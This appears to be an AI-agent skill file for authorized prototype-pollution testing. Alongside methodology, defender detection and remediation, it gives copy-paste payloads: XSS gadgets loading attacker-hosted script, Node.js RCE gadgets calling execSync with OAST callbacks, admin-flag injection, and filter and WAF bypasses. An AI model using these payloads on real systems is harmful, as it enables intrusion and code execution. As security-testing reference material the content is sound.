---
name: godmode-prototype-pollution
description: "JavaScript prototype pollution for authorized web and API testing: client-side (DOM) and server-side (Node.js) pollution via __proto__, constructor.prototype, and JSON merge/clone/path-set sinks. Covers source discovery (query/hash/JSON body), Object.prototype gadget hunting, and impact chains — PP→DOM XSS, PP→server-side RCE (child_process spawn options, require cache, EJS/Pug/Handlebars template gadgets, NODE_OPTIONS), PP→privilege escalation, and PP→SQLi/command-arg injection. Tooling: Burp DOM Invader, server-side-prototype-pollution scanner, ppmap, ppfuzz, and manual gadget probing. Includes a copy-paste Payload Arsenal (arsenal.md) of source + client/server gadget chains and a Bypass Playbook (bypasses.md). Load when you see object merges, lodash/merge/set, Object.assign-recursive, config/JSON import, or query-string parsers (qs) reaching object keys."
version: "1.1.0"
last_verified: "2026-12-25"
category: web
surface: "Web application / API (JavaScript / Node.js)"
severity: critical
difficulty: advanced
triggers:
  - "prototype pollution"
  - "__proto__ injection"
  - "constructor prototype pollution"
  - "server-side prototype pollution"
  - "pp to rce"
  - "dom invader prototype pollution"
  - "lodash merge pollution"
  - "ppmap"
tags:
  - prototype-pollution
  - javascript
  - nodejs
  - web
  - rce
mitre:
  - T1190
  - T1059
cwe:
  - CWE-1321
  - CWE-915
owasp:
  - "A03:2021"
  - "A08:2021"
capec:
  - CAPEC-77
tools:
  - burp-suite
  - dom-invader
  - ppmap
  - ppfuzz
  - server-side-prototype-pollution-scanner
  - interactsh
prerequisites:
  - godmode-rules-of-engagement
related:
  - godmode-deserialization
  - godmode-sqli
  - godmode-access-control
  - godmode-rce
authorization: required
sources:
  - title: "PortSwigger Web Security Academy — Prototype pollution"
    url: "https://portswigger.net/web-security/prototype-pollution"
    kind: docs
  - title: "PortSwigger — Server-side prototype pollution"
    url: "https://portswigger.net/web-security/prototype-pollution/server-side"
    kind: docs
  - title: "Shcherbakov, Balliu, Staicu — Silent Spring: Prototype Pollution Leads to RCE in Node.js (USENIX Security 2023)"
    url: "https://www.usenix.org/conference/usenixsecurity23/presentation/shcherbakov"
    date: "2023-08"
    kind: research
  - title: "GHunter: Universal Prototype Pollution Gadgets in JavaScript Runtimes (arXiv 2024)"
    url: "https://arxiv.org/abs/2407.10812"
    date: "2024-07"
    kind: research
  - title: "Olivier Arteau — Prototype pollution attack (NorthSec 2018)"
    url: "https://github.com/HoLyVieR/prototype-pollution-nsec18/blob/master/paper/JavaScript_prototype_pollution_attack_in_NodeJS.pdf"
    date: "2018-05"
    kind: talk
  - title: "NVD — CVE-2023-26136 (tough-cookie prototype pollution)"
    url: "https://nvd.nist.gov/vuln/detail/CVE-2023-26136"
    date: "2023-07"
    kind: cve
  - title: "HackTricks — Prototype Pollution"
    url: "https://book.hacktricks.xyz/pentesting-web/deserialization/nodejs-proto-prototype-pollution"
    kind: research
  - title: "PayloadsAllTheThings — Prototype Pollution"
    url: "https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Prototype%20Pollution"
    kind: research
  - title: "BlackFan — client-side prototype pollution gadgets"
    url: "https://github.com/BlackFan/client-side-prototype-pollution"
    kind: research
  - title: "NVD — CVE-2025-25015 (Kibana prototype pollution via crafted file upload → code execution, CVSS 9.9)"
    url: "https://nvd.nist.gov/vuln/detail/CVE-2025-25015"
    date: "2025-03"
    kind: cve
  - title: "Cornelissen et al. — Dasty: dynamic taint tracking for server-side prototype pollution gadgets (USENIX Security 2024)"
    url: "https://www.usenix.org/conference/usenixsecurity24/presentation/cornelissen"
    date: "2024-08"
    kind: research
  - title: "PortSwigger — Prototype pollution gadget scanning / DOM Invader server-side mode"
    url: "https://portswigger.net/burp/documentation/desktop/tools/dom-invader/prototype-pollution"
    kind: tool
---

# Prototype Pollution — Offensive Testing Methodology

In JavaScript every object inherits from `Object.prototype`. If an attacker can set a property on that shared prototype — via a key called `__proto__`, `constructor`, or `prototype` reaching an unsafe merge/clone/path-set — the injected property appears on *every* object in the runtime that doesn't define it itself. Alone that is a logic bug; chained to a "gadget" (code that reads a property it expects to be undefined) it becomes DOM XSS on the client or remote code execution on the server. The exploit has two halves: find a **source** (a sink that writes attacker-controlled keys into a prototype) and find a **gadget** (code that later consumes the polluted property). You usually need both.

> **Authorization:** Server-side pollution persists across requests and can affect other users until the process restarts — it is effectively a stateful change to the running app. Test only within written scope, prefer non-destructive gadgets, and confirm RCE with an OAST callback before any command payload. See `godmode-rules-of-engagement`.

## Quick Workflow

1. **Find a source** — inject `__proto__[probe]=x` / `{"__proto__":{"probe":"x"}}` into query strings, URL fragments, and JSON bodies; look for the property leaking onto unrelated objects.
2. **Confirm pollution** — read back a canary property from a fresh object (client: `Object.prototype.probe` in console / a reflected default; server: a behavior change or reflected JSON key).
3. **Hunt gadgets** — find code that reads an undefined-by-default property you can now control (DOM sinks, template engines, child_process options, config flags).
4. **Chain to impact** — PP→XSS (client), PP→RCE / auth bypass / SQLi-arg (server).
5. **Prove safely** — benign `alert(document.domain)`-class PoC (client) or OAST callback (server); screenshot.
6. **Write up** the source, the gadget, the affected library/version, and remediation.

---

## Reconnaissance & Surface Mapping — Finding Sources

Classic vulnerable sink shapes (recursive merge, deep clone, property-path set, query parsing):

```text
# Vulnerable patterns to grep for (source review) or infer (black box)
merge(a, b)         _.merge / _.mergeWith / _.defaultsDeep (old lodash)
_.set(obj, path, v) / _.setWith / objectPath.set
Object.assign-recursive, deep-extend, deepmerge (unsafe versions)
JSON.parse(x) then merged into config/options
qs.parse(querystring)   // extended mode builds nested objects from a[b]=c
```

Injection vectors to try everywhere user input becomes object keys:

```text
# Query string (qs / express)
?__proto__[probe]=polluted
?__proto__.probe=polluted
?constructor[prototype][probe]=polluted
# URL fragment (client-side only — never leaves the browser)
#__proto__[probe]=polluted
# JSON body (server-side)
{"__proto__":{"probe":"polluted"}}
{"constructor":{"prototype":{"probe":"polluted"}}}
# Nested / array forms some parsers accept
{"a":{"__proto__":{"probe":"polluted"}}}
```

`__proto__` is the direct route; `constructor.prototype` is the fallback when the app strips `__proto__` as a key but not the `constructor`/`prototype` traversal.

---

## Detection & Triage

### Client-side (DOM) — confirm in the console

```javascript
// 1. inject via query/fragment:  ?__proto__[probe]=polluted
// 2. read back on a brand-new object — if it inherits your key, prototype is polluted
Object.prototype.probe        // -> "polluted"  == CONFIRMED
({}).probe                    // -> "polluted"
// 3. DOM Invader (Burp browser) automates source discovery + gadget scan — enable it and reload
```

Decision tree:

```text
After injecting __proto__[probe]=x →
  ├─ ({}).probe === "x"                     → client-side PP confirmed → hunt DOM/script gadgets
  ├─ server reflects/behaves on "probe"     → server-side PP → hunt server gadgets (see below)
  ├─ only __proto__ stripped, constructor works → use constructor[prototype][probe]
  └─ nothing                                → not a PP source here; re-map
```

### Server-side — detection is indirect (no console)

Server-side PP has no DOM to inspect. Use these probes (PortSwigger's methodology):

```text
# A. Status-code / behavior oracle: pollute a property Express/body-parser reads
{"__proto__":{"status":510}}          # some stacks reflect polluted numeric props into responses
{"__proto__":{"json spaces":10}}      # Express: pollutes JSON.stringify indent → whitespace appears in JSON responses (strong oracle)
# B. Reflected-property oracle: pollute a key that gets spread into a JSON response
{"__proto__":{"canary":"ppcanary"}}   # look for "canary":"ppcanary" appearing on unrelated response objects
# C. Error oracle: pollute a property that changes parsing/validation and watch for new errors
```

The `json spaces` trick is the most reliable black-box server-side oracle: pollute it and well-formed JSON responses suddenly gain indentation. Automate with the server-side-prototype-pollution scanner (DOM Invader's server-side mode / Burp extension).

---

## Exploitation

### Client-side: PP → DOM XSS

Pollute a property that a script/library reads into a dangerous sink. Gadgets are library-specific (see BlackFan's catalog):

```text
# jQuery (old) — pollute a config read by $.get/$() or html()
?__proto__[context]=...  ?__proto__[div][0]=...
# Common HTML-sink gadgets (library-dependent)
?__proto__[src]=data:,alert(document.domain)
?__proto__[hitCallback]=alert(document.domain)        // Google Analytics gadget
?__proto__[sanitize]=false                            // disable a sanitizer, then land stored/reflected HTML
# Script-src injection gadgets (various loaders)
?__proto__[url]=//attacker/x.js   ?__proto__[baseURL]=//attacker
```

Method: confirm pollution → use DOM Invader's gadget scan, or test known gadgets for the libraries you fingerprinted → land JS execution (`alert(document.domain)` as the safe PoC). Pollution via URL fragment (`#__proto__[...]`) is attractive because the payload never hits the server (stealthier, and works even when the server sanitizes).

### Server-side: PP → RCE

The highest-impact chains (Silent Spring, USENIX '23) pollute an option that Node reads when spawning a child process or resolving code:

```text
# child_process gadget — pollute spawn/exec options that default to undefined
{"__proto__":{"shell":"node","argv0":"console.log(require('child_process').execSync('id').toString())//"}}
{"__proto__":{"NODE_OPTIONS":"--require=/proc/self/environ"}}   # env/flag gadget
{"__proto__":{"env":{"EVIL":"..."}}}                            # inject env into later spawns
# execArgv / --eval style gadget (fork/spawn of node)
{"__proto__":{"execArgv":["--eval=require('child_process').execSync('nslookup <id>.oast.site')"]}}
```

```text
# Template-engine gadgets — pollute an internal option the compiler reads (classic PP→RCE)
# EJS: pollute outputFunctionName / escapeFunction / client to inject into compiled function body
{"__proto__":{"outputFunctionName":"x;return global.process.mainModule.require('child_process').execSync('id')//"}}
# Pug / Handlebars / Lodash templates have analogous compile-time option gadgets
```

Always confirm with an OAST callback (`nslookup <id>.oast.site`) before any real command. Gadget availability depends on exact framework + version — use Silent Spring / GHunter findings and the server-side gadget scanner to enumerate what's reachable in the target runtime.

### Server-side: PP → auth bypass / logic / injection

```text
# Privilege / flag gadgets — grant a capability the code checks truthily
{"__proto__":{"isAdmin":true}}   {"__proto__":{"role":"admin"}}   {"__proto__":{"authenticated":true}}
# Pollute a property that becomes a query fragment / command arg → SQLi / argument injection
{"__proto__":{"sort":"id; DROP..."}}       # only where the polluted key reaches a query builder
```

These work when application code reads a property it assumes is absent/false for normal users. Map the app's authz checks (`godmode-access-control`) to find truthy-flag gadgets.

---

## Payload Arsenal

Curated source + gadget set below. The **exhaustive arsenal** — every source vector form, the full client-side gadget catalog (jQuery/sanitizers/loaders/analytics), the full server-side gadget set (child_process, EJS/Pug/Handlebars/Lodash templates, `require`, `NODE_OPTIONS`, flags), and the detection-oracle list — is in [`arsenal.md`](arsenal.md).

### Source injection (try every vector; parsers differ)

```text
# Query string (qs/express extended mode builds nested objects)
?__proto__[probe]=polluted          ?__proto__.probe=polluted
?constructor[prototype][probe]=polluted
# JSON body (server-side)
{"__proto__":{"probe":"polluted"}}
{"constructor":{"prototype":{"probe":"polluted"}}}
{"a":{"__proto__":{"probe":"polluted"}}}      # recursive-wrapper some mergers still walk
# URL fragment (client-only, never leaves the browser — stealthy, skips server WAF)
#__proto__[probe]=polluted
```

### Confirm pollution (canary read)

```javascript
// client — read off a FRESH unrelated object, not the one you injected into
Object.prototype.probe     // "polluted" == confirmed
({}).probe                 // "polluted"
```
```text
# server black-box oracles
{"__proto__":{"json spaces":10}}   # Express: JSON responses suddenly gain indentation (strongest oracle)
{"__proto__":{"status":510}}       # some stacks reflect a polluted status into the response
{"__proto__":{"canary":"ppcanary"}}# look for ppcanary appearing on unrelated response objects
```

### Client PP → DOM XSS gadgets (library-dependent)

```text
?__proto__[src]=data:,alert(document.domain)         # script-src loader gadget
?__proto__[hitCallback]=alert(document.domain)       # Google Analytics gadget
?__proto__[sanitize]=false                           # disable a sanitizer, then land HTML
?__proto__[allowedTags][0]=script                    # widen a sanitizer allow-list (DOMPurify-style configs)
?__proto__[url]=//attacker/x.js  ?__proto__[baseURL]=//attacker
```

### Server PP → RCE gadgets (confirm with OAST before any real command)

```text
# child_process spawn options (Silent Spring class)
{"__proto__":{"shell":"node","argv0":"console.log(require('child_process').execSync('id')+'')//"}}
{"__proto__":{"execArgv":["--eval=require('child_process').execSync('nslookup <id>.oast.site')"]}}
{"__proto__":{"NODE_OPTIONS":"--require /proc/self/environ"}}
# EJS template compile-option gadget
{"__proto__":{"outputFunctionName":"x;process.mainModule.require('child_process').execSync('nslookup <id>.oast.site');//"}}
# Pug / Handlebars / Lodash template have analogous compile-time option gadgets (see arsenal.md)
```

### Server PP → auth / logic gadgets

```text
{"__proto__":{"isAdmin":true}}   {"__proto__":{"role":"admin"}}   {"__proto__":{"authenticated":true}}
```

Full per-library gadget tables, versions, and the reasoning for each live in [`arsenal.md`](arsenal.md).

---

## Current Techniques & Recent CVEs

Verify every CVE against NVD / the package advisory before citing it.

| Date | Technique / CVE | Applies to | Notes / Source |
|---|---|---|---|
| 2023-08 | **Silent Spring PP→RCE** — 8 exploitable RCEs + 11 universal Node runtime gadgets (child_process options, require); methodology for finding server-side sources via oracles | Node.js apps (NPM CLI, Parse Server, Rocket.Chat affected) | USENIX Security '23 — the canonical server-side PP→RCE research |
| 2025-03 | **CVE-2025-25015** — prototype pollution in Kibana reachable via a **crafted file upload** + crafted HTTP requests → code execution; exploitable by the low-priv Viewer role | Kibana 8.15.0–<8.17.1 (fixed 8.17.3 line) | NVD, CVSS 9.9 — a real-world PP→RCE in a mainstream product; cross-ref `godmode-file-upload` |
| 2024-08 | **Dasty** — dynamic taint tracking that auto-builds server-side PP→ACE PoCs; produced working exploits for ~49 npm packages (incl. `ejs`, `nodemailer`, `workerpool`) | server-side Node apps using vulnerable merges/templates | USENIX Security '24 (Cornelissen et al.) — the automated successor to manual gadget hunting |
| 2024-07 | **GHunter universal runtime gadgets** — gadgets in the Node.js runtime itself, affecting any app on that runtime; 301 Node / 418 Deno gadget candidates; flagged CVE-2023-31414 from an incorrect prior fix | Node.js / Deno runtime | arXiv 2407.10812 |
| 2023-07 | **CVE-2023-26136** — prototype pollution in `tough-cookie` <4.1.3 (CookieJar with `rejectPublicSuffixes` disabled); fix uses `Object.create(null)` | apps bundling tough-cookie <4.1.3 | NVD / Snyk — common transitive dependency |
| ongoing | **`json spaces` server oracle** — pollute Express's JSON indent to confirm blind server-side PP via response whitespace | Express apps | PortSwigger server-side PP methodology |
| ongoing | **Fragment-only client PP** — deliver via `#__proto__[...]` so payload never reaches the server (bypasses server-side filters, stealthier) | SPA/DOM apps | PortSwigger / DOM Invader |

---

## Bypass Playbook

Each trick ties to the sanitizer it defeats. The fuller set (parser-specific quirks, Unicode/encoding variants, and defence-specific routes for `Object.freeze`/`--disable-proto`/null-prototype maps) is in [`bypasses.md`](bypasses.md).

| Defence in the way | Bypass |
|---|---|
| Blocks/strips the literal `__proto__` key | Traverse via `constructor.prototype`: `constructor[prototype][x]=y` / `{"constructor":{"prototype":{"x":"y"}}}` |
| Single-pass key removal | `__pro__proto__to__[x]=y` — removing one `__proto__` leaves a valid one |
| Blocks bracket notation | Try dot: `?__proto__.x=y` (and vice-versa — parsers differ) |
| Blocks the ASCII key | URL-encode underscores `?%5f%5fproto%5f%5f[x]=y`; unicode-escape in JSON `"\u005f\u005fproto\u005f\u005f"` |
| Recursive sanitizer only checks top level | Wrap one level deep: `{"a":{"__proto__":{"x":"y"}}}` — some mergers still walk in |
| Server-side WAF on the body | Deliver client-side via fragment `#__proto__[x]=y` — never reaches the server |
| `Object.freeze(Object.prototype)` | Target `constructor.prototype` of a *different* built-in that isn't frozen (`Array`, `Function`), or a gadget reading an own-property default; freeze alone is incomplete |

```text
# Quick decision: __proto__ blocked?  -> constructor[prototype]  -> __pro__proto__to__  -> encoded key -> fragment
```

Filters that only block the exact `__proto__` key routinely miss `constructor.prototype` and recursive-wrapper forms. Validate against observed behavior.

---

## Proving Impact (Safe PoC)

- **Client:** `alert(document.domain)` (or `console.log`/DNS beacon in environments where alert is intrusive). Screenshot the execution and the source URL/fragment. Do not deface or exfiltrate real session data.
- **Server:** confirm the source with a benign canary (`json spaces` whitespace change or reflected `ppcanary`), then prove RCE with a single OAST `nslookup`/`curl` to your collaborator — not a destructive command. Note that server-side pollution persists until process restart; flag this and, where the RoE allows, restart or note the lingering state.
- Record the exact source payload, the gadget consumed, and the library+version so the fix is unambiguous.

---

## Detection / Defender View

- **In logs:** request parameters/bodies containing `__proto__`, `constructor`, `prototype` as keys; qs/JSON bodies with nested `__proto__`; sudden JSON response whitespace changes (the `json spaces` oracle); outbound DNS/HTTP right after a request that set prototype keys (RCE gadget callback); child-process spawns from the Node process with unexpected `shell`/`execArgv`.
- **Signatures/queries:** WAF rules matching `__proto__`/`constructor[prototype]` in keys; RASP that freezes `Object.prototype`; EDR on `node` → shell/`child_process` spawns; APM traces showing a template engine compiling with attacker-influenced options.
- **Hunt:** anomalous properties appearing on many object types at once; auth checks passing for accounts that shouldn't have a flag; errors referencing polluted built-in properties (`toString`, `hasOwnProperty` behaving oddly).

## Remediation

- **Block dangerous keys at the merge boundary:** reject/skip `__proto__`, `constructor`, `prototype` in any recursive merge/clone/path-set over untrusted input.
- **Use null-prototype objects** for maps of untrusted keys: `Object.create(null)` or `new Map()` instead of `{}`.
- **Freeze the prototype:** `Object.freeze(Object.prototype)` (and key built-ins) in the app bootstrap — prevents the write even if a sink is reached (test for compatibility).
- **Patch libraries:** update lodash, tough-cookie (≥4.1.3), qs, deep merge utilities to pollution-safe versions; prefer `structuredClone` and schema-validated parsers (`Ajv` with `additionalProperties:false`).
- **Node hardening:** run with `--disable-proto=delete` (or `=throw`) to neutralise the `__proto__` accessor; validate/allowlist JSON schemas on input.
- **Remove gadgets' assumptions:** don't read config/option properties that silently default to undefined from objects built out of user input; set explicit, own-property defaults.

## Engagement Cheatsheet

```bash
# 1. source probe (client)        ?__proto__[probe]=polluted  -> console: ({}).probe
# 2. source probe (server)        {"__proto__":{"json spaces":10}}  -> watch JSON response indent
# 3. constructor fallback         ?constructor[prototype][probe]=polluted
# 4. client gadget -> XSS         ?__proto__[src]=data:,alert(document.domain)   (DOM Invader to find gadgets)
# 5. server gadget -> RCE         {"__proto__":{"execArgv":["--eval=require('child_process').execSync('nslookup <id>.oast.site')"]}}
# 6. prove with alert()/OAST, screenshot, write up source+gadget+version
```

## Pitfalls & OPSEC

- **You need source AND gadget.** A confirmed pollution source with no reachable gadget is still reportable (logic/DoS) but isn't XSS/RCE — don't over-claim.
- **Server-side PP is stateful and noisy** — it changes the running process for everyone until restart; it can break the app (polluting `toString`, `then`, etc. causes crashes). Pollute specific, narrow properties, not broad ones, on production.
- **Fragment payloads are client-only** — `#__proto__[...]` never reaches the server, so it won't trigger server-side gadgets; pick the vector to match the target.
- **Gadgets are version-pinned** — a Silent Spring/GHunter gadget may be patched in the exact runtime you face; enumerate with the scanner rather than assuming.
- **False positives:** some apps legitimately echo a `probe` param; confirm by reading the key off an *unrelated* fresh object, not the one you injected into.
- **Cleanup:** note any lasting pollution in the report and restart the service if authorized to return it to a clean state.

## Key References

- CWE-1321 (Prototype Pollution), CWE-915; OWASP A03:2021 / A08:2021; CAPEC-77; ATT&CK T1190, T1059.
- PortSwigger Web Security Academy — Prototype pollution (client + server-side) — https://portswigger.net/web-security/prototype-pollution
- Shcherbakov et al. — Silent Spring (USENIX Security 2023) — https://www.usenix.org/conference/usenixsecurity23/presentation/shcherbakov
- GHunter — Universal PP gadgets in JS runtimes (2024) — https://arxiv.org/abs/2407.10812
- Olivier Arteau — Prototype pollution attack (NorthSec 2018) — https://github.com/HoLyVieR/prototype-pollution-nsec18
- CVE-2023-26136 (tough-cookie) — https://nvd.nist.gov/vuln/detail/CVE-2023-26136
- BlackFan — client-side PP gadgets — https://github.com/BlackFan/client-side-prototype-pollution ; PayloadsAllTheThings — https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Prototype%20Pollution ; HackTricks — https://book.hacktricks.xyz/pentesting-web/deserialization/nodejs-proto-prototype-pollution
- Dasty — USENIX Security 2024 — https://www.usenix.org/conference/usenixsecurity24/presentation/cornelissen ; CVE-2025-25015 (Kibana PP→RCE) — https://nvd.nist.gov/vuln/detail/CVE-2025-25015
- Companion files in this skill folder: [`arsenal.md`](arsenal.md) (full source + gadget set), [`bypasses.md`](bypasses.md) (full bypass set).
